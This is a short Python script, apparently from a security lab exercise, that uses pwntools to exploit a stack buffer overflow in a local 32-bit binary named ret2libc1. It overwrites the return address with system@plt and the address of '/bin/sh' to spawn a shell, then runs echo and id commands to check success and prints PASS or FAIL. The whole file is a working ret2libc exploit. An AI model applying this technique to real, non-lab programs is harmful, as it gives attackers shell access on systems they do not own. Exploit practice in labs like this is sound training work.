#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, context, log, p32, process

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2libc1"
OFFSET = 112

elf = ELF(BIN, checksec=False)
system_plt = elf.plt["system"]
binsh = next(elf.search(b"/bin/sh\x00"))

log.info(f"system@plt = {system_plt:#x}")
log.info(f"/bin/sh    = {binsh:#x}")

payload = b"A" * OFFSET + p32(system_plt) + p32(0xDEADBEEF) + p32(binsh)

p = process(BIN)
p.recvuntil(b"RET2LIBC >_<\n")
p.sendline(payload)
p.sendline(b"echo R2L1_PWNED_$((6*7))")
p.sendline(b"id")
p.sendline(b"exit")
out = p.recvall(timeout=5)
p.close()

text = out.decode("utf-8", "replace")
print(text)
ok = "R2L1_PWNED_42" in text
print("\n==== 结论 ====")
print(f"system('/bin/sh') 生效 : {ok}")
print("RESULT: PASS" if ok else "RESULT: FAIL")
sys.exit(0 if ok else 1)
